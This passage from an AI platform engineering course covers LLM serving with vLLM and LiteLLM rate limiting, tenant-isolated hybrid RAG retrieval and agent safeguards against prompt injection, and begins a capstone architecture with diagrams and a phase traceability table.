| **`FP8`** | `1.0 B` | `~8 GB` | `~70 GB` | **Sweet spot** on H100/H200/L40S — ~2× throughput, minimal loss |
| **`INT4` (AWQ/GPTQ)** | `0.5 B` | `~4 GB` | `~35 GB` | Fits single consumer/enterprise GPU; test eval accuracy carefully |

### Hosted API vs. Self-Hosted `vLLM` vs. Local Ollama

| Criteria | **Hosted LLM API** | **Self-Hosted `vLLM v0.35.0`** | **Ollama `v0.40.25`** |
| :--- | :--- | :--- | :--- |
| **Data Residency** | Third-party cloud (check ZDR/BAA!) | **Full VPC isolation** | Local laptop / air-gap dev box |
| **Idle Cost** | **`$0` at low traffic** | **High** (reserved GPUs bill 24×7!) | Local hardware |
| **Break-Even Fit** | Spiky traffic, frontier reasoning | High steady RPS, privacy, predictable latency | Developer prototyping & CI smoke tests |

## 18.3 API Gateway Controls: TPM Rate Limits, Routing & FinOps

- **Why Requests/Min (RPM) Fails for LLMs:** A single `100,000`-token RAG request costs `200×` more GPU compute and dollars than a `500`-token chat ping! Enforce **Tokens Per Minute (TPM)** + **per-tenant daily USD budgets** inside **LiteLLM**!
- **Tiered Model Routing:** Send classification/extraction/FAQ traffic to `local-vllm-small` (`$0.0001/$0.0002` per 1k illustrative), medium tasks to `hosted-balanced`, and reserve `hosted-frontier` strictly for complex reasoning or `>32k` contexts — routinely cutting LLM spend **50–70%**!
- **Security Note:** Always pin **LiteLLM `v1.108.35 LTS` or `v1.114.2+`** (patched December 2026 auth/security advisories) and keep `/dev/shm` sized (`8Gi`) on GPU pods for NCCL tensor-parallel IPC!

## 18.4 LLMOps Troubleshooting Playbook

| Symptom | Root Cause | Diagnostic Check | Fix |
| :--- | :--- | :--- | :--- |
| **vLLM OOM / crash on startup** | Weights + KV cache > VRAM, or default `gpu-memory-utilization` | `nvidia-smi` + vLLM startup logs | Lower `--max-model-len`, switch to **FP8/INT4**, or add tensor parallelism |
| **High `TTFT` spike** | Long RAG prompts or waiting queue saturated | `vllm:time_to_first_token_seconds` & queue gauge | Cap prompt size, enable prefix caching, scale GPU replicas |
| **NCCL crash on multi-GPU pod** | Default Docker/K8s **`/dev/shm` is `64 MB`!** | NCCL shared-memory error in logs | Mount `emptyDir: { medium: Memory, sizeLimit: 8Gi }` at `/dev/shm` |
| **Surprise `$10k` token bill** | Uncapped agent loop hitting frontier model | `nexus_llm_cost_usd_total{tenant=...}` | Enforce TPM token bucket + daily USD hard stop + tiered routing |
| **Proxy buffers SSE output** | Nginx/ALB buffering delays streaming tokens | `curl -N` checks chunk arrival | Set `proxy_buffering off;` (Phase 02!) + `text/event-stream` |

---

<!-- SOURCE: chapters/phase_18_llmops/02_project_exercises_interviews.md -->

# Phase 18 (Part 2) — Project 18, Exercises & Interview Prep

## 18.5 Industry Project 18: Scalable Multi-Model LLM Gateway (`projects/phase-18-llmops-gateway/`)

```text
projects/phase-18-llmops-gateway/
├── k8s/vllm-deployment.yaml   # vLLM v0.35.0 GPU Deployment (/dev/shm 8Gi, GPU taint)
├── src/llm_gateway.py         # VRAM estimator, TPM token bucket, tiered router & /metrics
└── tests/test_llmops.py       # 3 unit tests (VRAM math, TPM 429/refill, routing/cost/manifest)
```

### Kubernetes `vLLM v0.35.0` GPU Manifest (`k8s/vllm-deployment.yaml`)

```yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: vllm-inference
  namespace: nexus-ai
spec:
  replicas: 1
  selector: { matchLabels: { app: vllm-inference } }
  template:
    metadata: { labels: { app: vllm-inference } }
    spec:
      tolerations:
        - { key: nvidia.com/gpu, operator: Exists, effect: NoSchedule }
      containers:
        - name: vllm
          image: vllm/vllm-openai:v0.35.0
          args: ["--model=meta-llama/Llama-3.1-8B-Instruct", "--max-model-len=8192", "--gpu-memory-utilization=0.90"]
          ports: [{ containerPort: 8000, name: http }]
          resources:
            limits: { nvidia.com/gpu: "1", memory: 32Gi }
          volumeMounts: [{ name: dshm, mountPath: /dev/shm }]
          readinessProbe:
            httpGet: { path: /health, port: http }
            initialDelaySeconds: 60
            periodSeconds: 10
      volumes:
        - name: dshm
          emptyDir: { medium: Memory, sizeLimit: 8Gi }
```

### Run & Verify Locally

```bash
python -m unittest discover -s projects/phase-18-llmops-gateway/tests -v
```

- **Verified offline:** `test_llmops.py` confirms VRAM sizing (`BF16`/`FP8`/`INT4`), **TPM token-bucket `429` rejection + refill recovery**, tiered routing cost calculation, Prometheus `/metrics` output, and valid `vLLM v0.35.0` GPU manifest fields (`/dev/shm`, toleration, `nvidia.com/gpu`).

## 18.6 Exercises (Section H)
- **Beginner:** (1) Run `estimate_vram_gb(70, "bf16")` vs `"fp8"` vs `"int4"` in Python; (2) explain `TTFT` vs `TPOT` to a backend engineer.
- **Intermediate:** (3) Add a per-tenant **daily USD hard cap** returning `402`/`429` inside `LLMGateway.handle_request()`; (4) verify Nginx `proxy_buffering off` preserves token streaming.
- **Advanced:** (5) Deploy `Ollama v0.40.25` locally for dev parity, then stand up **LiteLLM `v1.108.35 LTS`** fronting both local and hosted fallback routes with Prometheus alerts on `429` spikes.

## 18.7 Interview Preparation (Section I)
1. **TTFT vs. TPOT?** TTFT (*Time To First Token*) measures prompt **prefill** latency (**compute-bound**); TPOT (*Time Per Output Token*) measures autoregressive **decode** speed (**memory-bandwidth-bound**).
2. **How does PagedAttention (`vLLM`) improve GPU throughput?** Virtualizes KV-cache allocations into non-contiguous fixed-size blocks (like OS RAM pages), eliminating pre-allocation waste and allowing larger continuous batches.
3. **Why rate-limit by TPM instead of RPM?** Prompt/completion sizes vary `100×`–`1000×`; RPM lets one massive prompt starve GPU compute and blow token budgets.
4. **Why mount `8Gi` memory `emptyDir` at `/dev/shm`?** Default container `/dev/shm` is `64 MB`, crashing multi-GPU NCCL shared-memory IPC during tensor-parallel startup.
5. **When should a team run self-hosted `vLLM` vs. hosted LLM APIs?** Use hosted APIs for spiky/low volume and frontier reasoning; self-host `vLLM` (`FP8`) when steady high volume, data residency, or predictable latency justifies 24×7 GPU spend.

---

<!-- SOURCE: chapters/phase_18_llmops/03_phase18_summary_and_references.md -->

# Phase 18 Summary, Checkpoints, and Next Steps

- **All 22 of 22 topics completed:** LLM prefill/decode internals, hosted vs local (**Ollama `v0.40.25`** / **Hugging Face** / **`vLLM v0.35.0`**), PagedAttention, continuous batching, VRAM sizing, quantization (`BF16`/`FP8`/`INT4`), `TTFT`/`TPOT`, **LiteLLM `v1.108.35 LTS`**, TPM rate limits, tiered routing, FinOps, and troubleshooting.
- **Project 18:** `projects/phase-18-llmops-gateway/` — **3/3** unit tests passing.
- **Next:** Proceed to **Phase 19 — RAG Systems, AI Agents and AgentOps** to build tenant-ACL hybrid RRF retrieval, prompt-injection defenses, durable agents, and **Langfuse `v4`** tracing.

---

<!-- SOURCE: chapters/phase_19_rag_agents/01_part1_rag_agents_agentops.md -->

# Phase 19 — RAG Systems, AI Agents and AgentOps

> **Verified Phase 19 Baseline (December 2026):**  
> **Vector DBs:** **Qdrant `v1.20.4`** (native BM25 + TurboQuant compression) | **pgvector `v1.0.0`** (HNSW iterative scans!) | **Redis 8**  
> **Orchestration & Queues:** **Spring AI `2.1.1`** (Spring Boot `4.2.1`, HITL confirmations!) | **LangGraph `1.3.6`** / LangChain `v1.7.0` | **OpenAI Agents SDK** | **Temporal `v1.33.0`** | **RabbitMQ / Kafka `4.2`**  
> **Observability & Evals:** **Langfuse `v4`** Server / Python SDK `v5` (OpenTelemetry-native tracing!)  
> **Companion Project:** `projects/phase-19-rag-agents/`

---

## 19.1 Production RAG Engineering Architecture (Topics 1–13)

Fine-tuning embeds static knowledge expensively and cannot enforce real-time per-user permissions. **Retrieval-Augmented Generation (RAG)** grounds LLM answers dynamically inside fresh, ACL-scoped enterprise documents with verifiable citations.

```mermaid
flowchart TB
    DOC["Docs / PDFs / Runbooks / Wikis"] --> ING["Async Ingestion (Kafka / Workers, Dedup + ACL Metadata)"]
    ING --> CHK["Chunking (Semantic / Recursive, ~10-15% Overlap)"]
    CHK --> EMB["Embeddings -> Vector DB (Qdrant v1.20 / pgvector v1.0 / Redis)"]
    Q["User Query + Verified Tenant ACL"] --> HYB["Hybrid Search: Dense Cosine + BM25 Lexical -> RRF Fusion"]
    EMB --> HYB
    HYB --> RR["Cross-Encoder Reranker (Top-20 -> Top-5)"]
    RR --> LLM["vLLM / Hosted LLM (Grounded Answer + Source Citations)"]
    LLM --> EVAL["RAG Eval (Recall@K, MRR, Faithfulness, Citation Accuracy)"]
```

### Key Production RAG Decisions

- **Vector DB Selection:**

| Engine | Core Strength | When to Pick |
| :--- | :--- | :--- |
| **`pgvector v1.0.0`** | ACID joins with relational ACL/user tables; HNSW iterative scans | Already running PostgreSQL 18; `< 10M` vectors; strict transactional consistency |
| **`Qdrant v1.20.4`** | Purpose-built filtered HNSW, **native BM25**, **TurboQuant** RAM savings | Multi-million-vector hybrid search, heavy payload filtering, dedicated AI search tier |
| **`Redis 8` / Valkey** | Sub-millisecond RAM lookups | **Semantic caching** (skip duplicate LLM calls!) & short-term conversation memory |

- **Chunking & Ingestion Pipelines:** Never chop PDFs blindly mid-table! Preserve headings/markdown boundaries (`~300–600` tokens with `10–15%` overlap), hash documents for idempotent deduplication, store `tenant_id`, `doc_version`, and `acl_groups` metadata on every chunk, and **delete stale chunks** when source docs are deleted/revoked!
- **Hybrid Search + Reciprocal Rank Fusion (RRF):** Pure dense embeddings miss exact SKUs, UUIDs, and error codes (`ORA-01017`, `exit 137`); pure BM25 misses synonyms (*"crash"* vs *"OOMKilled"*). **RRF** combines both ranked lists cleanly without fragile score scaling: `score(d) = sum(1 / (k + rank_i(d)))` (`k = 60` default). Follow with a **cross-encoder reranker** trimming `Top-20 → Top-5` before filling expensive LLM context!
- **RAG Evaluation:** Track **Retrieval** (`Recall@K`, `MRR`, `nDCG`) separately from **Generation** (**faithfulness/groundedness**, answer relevance, citation correctness) on a golden QA dataset in CI!

> [!WARNING]
> **Multi-Tenant Security Invariant:** **ALWAYS filter `tenant_id` and ACL groups inside the vector DB query *before* scoring or retrieving chunks.** Never retrieve global Top-20 and filter unauthorized chunks in Python *after* or—worse—inside the LLM prompt!

## 19.2 AI Agent Engineering & Production AgentOps (Topics 14–30)

```mermaid
flowchart TB
    USR["User Task + Tenant Claims"] --> GRD["Input Guardrail (Prompt Injection + PII Redaction)"]
    GRD --> ORC["Agent Orchestrator (LangGraph 1.3.6 / Spring AI 2.1.1 / Temporal 1.33.0)"]
    ORC --> MEM[("Persistent State & Checkpoints (Postgres / Redis)")]
    ORC --> TL["Scoped Tool Calling (Read-Only vs Approval-Gated Writes)"]
    TL -- "High-Risk Action (delete/refund/deploy)" --> HITL["Human-in-the-Loop Approval Gate"]
    ORC --> LF["Langfuse v4 (OTel Spans, Tokens, USD Cost, Tool Errors, Evals)"]
```

- **Agent Frameworks:**
  - **Spring AI `2.1.1`** — best for Java 25 / Spring Boot `4.2.1` teams integrating MCP tools, advisors, and **HITL confirmations** directly inside existing enterprise backends.
  - **LangGraph `1.3.6`** (LangChain `v1.7.0`) — explicit stateful directed graphs with cycles, checkpointing, and human interrupts for complex Python multi-agent pipelines.
  - **OpenAI Agents SDK** — lightweight Python/TS handoff & tracing primitives when standardizing on OpenAI-compatible APIs.
- **Durable Execution & Background Workers (`Temporal v1.33.0` + Kafka/RabbitMQ):** Long-running multi-step agents die midway on `504` timeouts, pod restarts, or 4-hour human approvals. **Temporal** persists workflow history event-by-event so retries, exponential backoff, timeouts, and post-approval resumptions execute **idempotently without double-charging or duplicating side effects!**
- **Top Agent Security Risk — Indirect Prompt Injection:**
  1. Treat **retrieved RAG PDFs, tickets, emails, and scraped web pages as UNTRUSTED DATA** — never concatenate them directly into system-role instructions!
  2. **Least-privilege tool scoping:** Separate read tools (`get_order`) from mutating/destructive tools (`issue_refund`, `prod_deploy`, `delete_resource`).
  3. **HITL approval gates:** Pause execution durably until a human approves high-impact mutations with full parameter preview.
  4. **Hard runaway-spend limits:** Enforce `max_steps`, wall-clock timeouts, per-run token/USD caps, and Phase 18 gateway **TPM limits**!
- **Observability & Evals (`Langfuse v4` / SDK `v5`):** OpenTelemetry-native traces capture every agent span (retrieval latency, chunks kept/blocked, tool args/results, TTFT, USD cost, user feedback) unified with Phase 14's collector!

## 19.3 RAG & AgentOps Troubleshooting Playbook

| Symptom | Root Cause | Diagnostic Check | Fix |
| :--- | :--- | :--- | :--- |
| **Agent hallucinates despite RAG** | Bad chunking, weak recall, or noisy Top-20 context | Inspect `hybrid_retrieval` span in **Langfuse `v4`** | Add RRF hybrid search + cross-encoder reranker; tune overlap |
| **Cross-tenant text leaked** | Post-retrieval ACL filtering or missing payload index | Audit query filter params + red-team test | Enforce mandatory `tenant_id` pre-filter in DB query |
| **Looping agent drains `$200` fast** | Missing `max_steps` / retry cap / gateway budget | Langfuse trace span count + LiteLLM cost metric | Enforce `max_steps`, idempotency keys, daily USD cap |
| **Double refund on timeout retry** | Non-idempotent tool executed after transient `504` | Temporal activity retry history | Pass idempotency keys to downstream payment/write APIs |
| **Hijacked tool call from PDF** | **Indirect prompt injection** in retrieved chunk | Review guardrail span + raw chunk text | Filter untrusted chunks, isolate system/data roles, require HITL |

---

<!-- SOURCE: chapters/phase_19_rag_agents/02_project_exercises_interviews.md -->

# Phase 19 (Part 2) — Project 19, Exercises & Interview Prep

## 19.4 Industry Project 19: Guarded Multi-Agent Hybrid RAG (`projects/phase-19-rag-agents/`)

```text
projects/phase-19-rag-agents/
├── README.md
├── src/rag_agent_platform.py   # Chunking, ACL-filtered RRF search, injection guard, HITL, traces
└── tests/test_rag_agents.py    # 3 offline unit tests verifying core security/agent invariants
```

### Core Security & Retrieval Logic (`src/rag_agent_platform.py`)

```python
def search_hybrid(self, query: str, *, tenant_id: str, top_k: int = 3, rrf_k: int = 60):
    # Security: filter by tenant_id BEFORE scoring or returning chunks!
    allowed = [c for c in self.chunks if c.tenant_id == tenant_id]
    if not allowed:
        return []
    q_tokens = set(tokenize(query))
    q_vec = embed_hash_vector(query)
    lex_ranked = sorted(allowed, key=lambda c: sum(1 for t in c.tokens if t in q_tokens) / max(1, len(c.tokens)), reverse=True)
    vec_ranked = sorted(allowed, key=lambda c: cosine(q_vec, c.vector), reverse=True)
    rrf_scores, by_id = {}, {}
    for rank, c in enumerate(lex_ranked, start=1):
        rrf_scores[c.chunk_id] = rrf_scores.get(c.chunk_id, 0.0) + 1.0 / (rrf_k + rank)
        by_id[c.chunk_id] = c
    for rank, c in enumerate(vec_ranked, start=1):
        rrf_scores[c.chunk_id] = rrf_scores.get(c.chunk_id, 0.0) + 1.0 / (rrf_k + rank)
    fused = sorted(rrf_scores.items(), key=lambda kv: kv[1], reverse=True)[:top_k]
    return [(by_id[cid], round(score, 6)) for cid, score in fused]
```

### Run & Verify Locally

```bash
python -m unittest discover -s projects/phase-19-rag-agents/tests -v
```

- `tests/test_rag_agents.py` verifies **3/3 offline unit tests** (`0.001s`): tenant ACL isolation, prompt-injection blocking on both user queries and poisoned RAG chunks, HITL approval gating for `prod_deploy`, and `BLOCKED` trace span emission (offline simulation uses deterministic hash embeddings rather than live Qdrant/pgvector, Langfuse, or Temporal servers).

## 19.5 Exercises (Section H)
- **Beginner:** (1) Run `test_rag_agents.py`; (2) ingest a new doc for tenant `"globex"` and prove `"acme"` never receives it.
- **Intermediate:** (3) Add a unit test asserting `ABORTED_STEP_CAP` when `max_steps=1`; (4) replace hash vectors with real dense embeddings against local **Qdrant `v1.20.4`** or **`pgvector v1.0.0`**.
- **Advanced:** (5) Wrap the HITL `AWAITING_APPROVAL` step inside a **Temporal `v1.33.0`** signal workflow and export spans to **Langfuse `v4`** via Phase 14's OTel collector!

## 19.6 Interview Preparation (Section I)
1. **Why hybrid search + RRF over pure dense vector search?** Dense embeddings miss exact error codes, SKUs, and acronyms; BM25 misses semantic synonyms. **RRF** combines both ranks without fragile cross-model score normalization!
2. **Qdrant `v1.20` vs. `pgvector v1.0`?** `pgvector` keeps transactional ACL joins inside existing PostgreSQL 18; `Qdrant` shines for high-scale multi-million-vector filtered hybrid BM25 + dense search with TurboQuant RAM savings.
3. **What is indirect prompt injection?** Malicious instructions embedded inside *retrieved PDFs, emails, or web pages* attempting to hijack tool calls! Mitigate with strict data/instruction separation, chunk screening, least-privilege tools, and **HITL approval gates**.
4. **Why Temporal `v1.33` for production agents?** Event-sourced durable checkpoints survive pod restarts, LLM `504`s, and multi-hour human approvals cleanly without re-running non-idempotent side effects!
5. **How do you prevent runaway agent spend?** Hard `max_steps`, wall-clock timeout, per-run token/USD budget caps, idempotent tool retries, and Phase 18 gateway **TPM rate limits**!

---

<!-- SOURCE: chapters/phase_19_rag_agents/03_phase19_summary_and_references.md -->

# Phase 19 Summary, Checkpoints, and Next Steps

- **All 30 of 30 topics completed:** RAG chunking/ingestion/eval, **Qdrant `v1.20.4`**, **`pgvector v1.0.0`**, Redis semantic cache, hybrid BM25 + dense **RRF**, reranking, **Spring AI `2.1.1`**, **LangGraph `1.3.6`**, OpenAI Agents SDK, **Temporal `v1.33.0`**, prompt-injection defense, HITL gates, **Langfuse `v4`** OTel tracing, and troubleshooting.
- **Project 19:** `projects/phase-19-rag-agents/` — **3/3** offline unit tests passing (swap hash embeddings for live Qdrant/pgvector + Langfuse OTel collector in production).
- **Next:** Proceed to **Phase 20 — Enterprise Production Engineering and Final Capstone** uniting all 19 phases into the **NexusFlow Enterprise AI Engineering Platform**.

---

<!-- SOURCE: chapters/phase_20_capstone/01_part1_unified_architecture.md -->

# Phase 20 — Enterprise Production Engineering and Final Capstone

> **Verified Phase 20 Capstone Baseline (December 2026 — All 20 Phases Consolidated):**  
> **Application:** Java `25 LTS` + Spring Boot `4.2.1` | Python `3.14`/`3.13` + FastAPI `0.168.x` | React/Angular | Kubernetes Gateway API  
> **Data & Messaging:** PostgreSQL `18` | Redis `8.2` / Valkey | Apache Kafka `4.2.0` (KRaft) | Amazon S3 | Qdrant `v1.20.4` & `pgvector v1.0.0`  
> **AI & AgentOps:** MLflow `v3.18.2` | Airflow `v3.4.1` | KServe `v0.17` | `vLLM v0.35.0` | LiteLLM `v1.108.35 LTS` | Spring AI `2.1.1` | LangGraph `1.3.6` | Temporal `v1.33.0` | Langfuse `v4`  
> **DevOps & Platform:** Git `2.98` | GitHub Actions (`checkout@v7`) | Jenkins `2.580.3` | Maven `3.9.16`/`3.10.3` | Docker `v29+` | Terraform `>=1.10` (AWS Provider `~>6.0`) | Ansible `2.22` | EKS `1.37` / K8s `v1.38` | Helm `4` | Argo CD `v3.6.7`  
> **Observability & Security:** Prometheus `v3.17.0` | Grafana `v13.4.1` | Loki `v3.7.11` | OpenSearch/ELK | OTel `v0.167.0` | Vault `v2.2.3` / OpenBao `v2.7.4` | Trivy `v0.77.0` | Cosign `v3.1.7` | Kyverno `v1.20.0`  
> **Capstone Project:** `projects/phase-20-enterprise-capstone/`

---

## 20.1 Unifying All 7 Layers: The NexusFlow Enterprise AI Platform

Phases 01–19 built every layer of a modern enterprise software and AI organization independently. **Phase 20** integrates them into a single coherent production platform—**NexusFlow**—capable of building, deploying, securing, scaling, observing, and operating **conventional microservices, classical ML models, LLM gateways, hybrid RAG pipelines, and durable multi-agent workflows** under one shared set of SRE, security, and FinOps contracts.

```mermaid
flowchart TB
    USR["External Users & Enterprise API Clients"] --> EDGE["Route 53 + AWS WAF + CloudFront / ALB"]
    EDGE --> GW["Kubernetes Gateway API (Envoy / HTTPRoute, TLS 1.3)"]

    subgraph APP["Application Layer (EKS 1.37 / Helm 4 / PSS Restricted)"]
        UI["React / Angular Web UI"]
        SB["Java 25 / Spring Boot 4.2.1 Microservices (Order, Billing, Auth)"]
        AIAPI["Python / FastAPI 0.168.x AI Orchestrator"]
        AG["Agent Workers (LangGraph 1.3.6 / Spring AI 2.1.1 / Temporal 1.33.0)"]
    end

    GW --> UI
    GW --> SB
    GW --> AIAPI
    AIAPI --> AG

    subgraph DATA["Data & Event Layer (Multi-AZ Encrypted)"]
        PG[("PostgreSQL 18 Multi-AZ + pgvector 1.0")]
        RD[("Redis 8.2 / Valkey Cluster")]
        KF["Apache Kafka 4.2.0 KRaft"]
        QD[("Qdrant v1.20.4 Vector DB")]
        S3[("Amazon S3 (Artifacts, DVC, Models, Backups)")]
    end

    SB --> PG
    SB --> RD
    SB --> KF
    AIAPI --> RD
    AG --> QD
    AG --> PG
    KF --> AG

    subgraph AI["AI, ML & LLM Layer (GPU Node Pools via Karpenter)"]
        MLR["MLflow v3.18.2 Registry (@champion) + Airflow v3.4.1"]
        MLS["ML Inference Service (KServe v0.17 / FastAPI + Drift PSI)"]
        LGW["LiteLLM v1.108.35 LTS Gateway (TPM, Routing, Cost Caps)"]
        VLLM["vLLM v0.35.0 (PagedAttention, FP8, Continuous Batching)"]
    end

    AIAPI --> MLS
    AIAPI --> LGW
    AG --> LGW
    LGW --> VLLM
    MLR --> MLS
    MLR --> S3

    subgraph OBS["Observability Layer"]
        OTEL["OTel Collector v0.167.0"]
        PROM["Prometheus v3.17.0 + Alertmanager"]
        LOKI["Loki v3.7.11 / OpenSearch (ELK)"]
        GRAF["Grafana v13.4.1 (SLO & FinOps Dashboards)"]
        LF["Langfuse v4 (Agent/RAG Traces & Evals)"]
    end

    APP -. "OTLP" .-> OTEL
    AI -. "OTLP /metrics" .-> OTEL
    OTEL --> PROM
    OTEL --> LOKI
    OTEL --> LF
    PROM --> GRAF
    LOKI --> GRAF

    subgraph SEC["Security & Policy Layer"]
        VB["Vault v2.2.3 / OpenBao v2.7.4 + ESO"]
        KYV["Kyverno v1.20.0 CEL ValidatingPolicy"]
        IAM["AWS IAM + EKS Pod Identity + KMS"]
    end

    SEC -. "Enforce & Inject" .-> APP
    SEC -. "Enforce & Inject" .-> AI
```

### Component Responsibilities & Communication Contracts

| Layer | Core Components | Key Protocol / Contract | Primary Source Phases |
| :--- | :--- | :--- | :--- |
| **OS & Edge** | Ubuntu `26.04`/`24.04` LTS, Nginx `1.30`, TLS `1.3` (`OpenSSL 3.5`), AWS WAF/ALB | HTTPS/TLS 1.3, HTTP/2/3, SSE (`proxy_buffering off`) | P01, P02, P05, P11 |
| **Application** | React/Angular UI, Spring Boot `4.2.1` (Java `25`), FastAPI `0.168.x` | REST/JSON, OpenAPI, W3C `traceparent` headers | P02, P06, P09, P12 |
| **Data & Events** | PostgreSQL `18`, Redis `8.2`/Valkey, Kafka `4.2` KRaft, S3, Qdrant `v1.20` / `pgvector 1.0` | TLS JDBC/SQL, RESP3, Kafka binary, S3 Gateway Endpoint, gRPC | P09, P11, P16, P19 |
| **AI Platform** | Airflow `v3.4`, MLflow `v3.18`, KServe `v0.17`, `vLLM v0.35`, LiteLLM, LangGraph/Spring AI, Temporal `v1.33` | OpenAI-compatible HTTP/SSE, `@champion` alias, RRF ACL filter, HITL gate | P16, P17, P18, P19 |
| **Delivery & IaC** | Git `2.98`, GitHub Actions (`checkout@v7`), Jenkins `2.580`, Maven, Docker `v29`, Terraform `>=1.10`, Helm `4`, Argo CD `v3.6` | OIDC keyless STS, SLSA/Cosign attestations, S3 `.tflock`, pull-based GitOps | P03, P04, P06–P10, P12–P13 |
| **Observability** | OTel `v0.167`, Prometheus `v3.17`, Grafana `v13.4`, Loki `v3.7`, ELK/OpenSearch, Langfuse `v4` | OTLP/gRPC, PromQL, structured JSON logs, trace correlation | P14, P17, P18, P19 |
| **Security** | IAM, EKS Pod Identity, KMS, Vault `v2.2`/OpenBao `v2.7`, ESO, Trivy `v0.77`, Cosign `v3.1`, Kyverno `v1.20` | Zero static keys, signed SBOMs, CEL admission deny, tenant ACLs | P01, P07, P11, P12, P15, P19 |

> [!NOTE]
> **Loki vs. ELK (OpenSearch) in Production:** NexusFlow defaults to **Loki `v3.7.11`** for cost-efficient label-indexed Kubernetes log retention, while enterprise compliance teams needing full-text arbitrary regex analytics, long-term SIEM correlation, or legacy Lucene queries add **OpenSearch / ELK** fed from the same **OTel Collector `v0.167.0`** pipeline—avoiding dual logging agents on application nodes.

---

## 20.2 End-to-End Request, RAG, ML, and Agent Sequence Flow

Understanding how a single user request traverses **every** layer simultaneously is essential for diagnosing latency, cost, and partial failures at 03:00.

```mermaid
sequenceDiagram
    autonumber
    actor User
    participant GW as Gateway API (TLS 1.3)
    participant SB as Spring Boot Order/API
    participant AI as FastAPI AI Orchestrator
    participant GRD as Input Guardrail
    participant VDB as Qdrant v1.20 / pgvector
    participant LLM as LiteLLM -> vLLM v0.35
    participant TMP as Temporal v1.33 Worker
    participant OTL as OTel -> Prom + Langfuse v4

    User->>GW: POST /api/v1/assistant/resolve (JWT, tenant_id)
    GW->>SB: Forward + W3C traceparent
    SB->>SB: Validate JWT, rate limit, fetch order state (PG18/Redis)
    SB->>AI: Invoke resolve request + tenant ACL claims
    AI->>GRD: Screen prompt injection & PII
    alt Prompt Injection Detected
        GRD-->>AI: BLOCKED (400)
        AI->>OTL: Emit blocked span + security metric
        AI-->>User: Safe refusal message
    else Safe Request
        AI->>VDB: Hybrid BM25+Dense RRF query (filtered by tenant_id)
        VDB-->>AI: Top-5 safe reranked chunks
        AI->>LLM: Chat completion (model route + TPM check + budget cap)
        LLM-->>AI: Grounded response + citations + token usage
        opt High-Risk Tool Action (refund / prod_deploy)
            AI->>TMP: Start durable workflow (HITL pause)
            TMP-->>AI: AWAITING_APPROVAL ticket
        end
        AI->>OTL: Export spans, TTFT/TPOT, USD cost, PSI & SLO metrics
        AI-->>SB: Structured JSON + trace_id
        SB-->>User: 200 OK (answer, citations, workflow_id)
    end
```
---

## 20.3 Zero-Trust Software & AI Supply-Chain Delivery Loop

```mermaid
flowchart TB
    DEV["Developer PR (Git 2.98 + Rulesets + Push Protection)"] --> CI["GitHub Actions (checkout@v7) / Jenkins 2.580"]
    CI --> TEST["Unit + Integration + Testcontainers + ML/RAG Evals"]
    TEST --> SEC["SAST (CodeQL) + SCA/Image (Trivy v0.77) + Checkov"]
    SEC --> ART["BuildKit Multi-Stage + SBOM (CycloneDX) + Cosign v3.1"]
    ART --> REG["Amazon ECR + MLflow v3.18 (@challenger -> @champion)"]
    REG --> GITOPS["Git Config Repo PR (Helm 4 / Kustomize Values)"]
    GITOPS --> ARGO["Argo CD v3.6.7 (--server-side Sync)"]
    ARGO --> KYV["Kyverno v1.20 CEL Admission (Verify Signature + PSS)"]
    KYV --> ROLL["Argo Rollouts Canary (PromQL SLO Metric Gate)"]
    ROLL -- "Burn Rate Spike" --> RB["Automated Instant Rollback"]
    ROLL -- "SLO Healthy" --> PROD["Production EKS 1.37 Fleet"]
```

**Why this separation holds under enterprise audits:**
- **CI never holds broad cluster-admin kubeconfigs** (Phase 07/13): CI builds, signs, and proposes a Git commit; **Argo CD `v3.6.7`** pulls verified manifests inside the cluster.
- **Immutable provenance:** Every container carries a **CycloneDX/SPDX SBOM** and **Cosign `v3.1.7`** signature verified at admission time by **Kyverno `v1.20.0`** before a pod can schedule.
- **Dual-pipeline parity:** Organizations migrating gradually from **Jenkins `2.580.3`** keep legacy Spring Boot monoliths on JCasC/Shared Libraries while onboarding AI services and Terraform stacks onto **GitHub Actions** OIDC pipelines—both converging on identical ECR, Trivy, Cosign, and Argo CD gates.

---

## 20.4 Multi-AZ High Availability & Cross-Region DR Topology

```mermaid
flowchart LR
    DNS["Route 53 Health Checks & Failover Routing"] --> PR["Primary Region (e.g., us-east-1)"]
    DNS -. "DR Failover" .-> DR["Secondary Region (e.g., us-west-2)"]

    subgraph PR["Primary Region (3 Availability Zones)"]
        ALB1["ALB / Gateway API"]
        EKS1["EKS 1.37 (AZ-a / AZ-b / AZ-c, Karpenter Spot+OD+GPU)"]
        RDS1[("RDS PostgreSQL 18 Multi-AZ")]
        KAF1["Kafka 4.2 KRaft (3 Brokers, RF=3, min.insync=2)"]
        S3_1[("S3 Versioned + Object Lock")]
    end

    subgraph DR["Warm-Standby DR Region"]
        EKS2["EKS 1.37 (Terraform IaC, Min Nodes)"]
        RDS2[("RDS Read Replica (Async Cross-Region)")]
        S3_2[("S3 CRR Bucket")]
    end

    ALB1 --> EKS1
    EKS1 --> RDS1
    EKS1 --> KAF1
    EKS1 --> S3_1
    RDS1 -. "Async Replication" .-> RDS2
    S3_1 -. "Cross-Region Replication" .-> S3_2
    EKS2 -. "Argo CD Same Git SHA" .-> EKS2
```

---

## 20.5 Master Traceability Matrix Across All 20 Phases

| Phase | Domain | Key Deliverable / Companion Project | Capstone Layer Integrated |
| :---: | :--- | :--- | :--- |
| **01** | Linux & OS | `projects/phase-01-linux-admin-toolkit/` | Hardened compute nodes, non-root UIDs, PSI, exit-code contract |
| **02** | Networking & Nginx | `projects/phase-02-nginx-reverse-proxy/` | TLS 1.3, HTTP/2/3, SSE streaming, upstream keepalive, `nftables` |
| **03** | Git & GitHub | `projects/phase-03-github-team-workflow/` | Rulesets, Push Protection, Conventional Commits, SemVer |
| **04** | Bash & Python Auto | `projects/phase-04-automation-toolkit/` | Atomic writes, `flock`, retry/jitter, tar-slip safety, 3-2-1-1-0 backups |
| **05** | Ansible | `projects/phase-05-ansible-fleet/` | Fleet baseline roles, Vault, dynamic EC2 inventory, Molecule |
| **06** | Build & Testing | `projects/phase-06-spring-build-testing/` | Maven/Gradle, JUnit `6.1.3`, JaCoCo `0.8.16`, Testcontainers, SonarQube |
| **07** | GitHub Actions | `projects/phase-07-github-actions/` | 8 CI/CD workflows, OIDC STS, SHA pinning, `checkout@v7` |
| **08** | Jenkins | `projects/phase-08-jenkins-enterprise/` | JCasC, Shared Libraries, ephemeral K8s build agents |
| **09** | Docker & Compose | `projects/phase-09-docker-stack/` | Multi-stage non-root images, BuildKit, PG18, Redis 8, Kafka 4.2 KRaft |
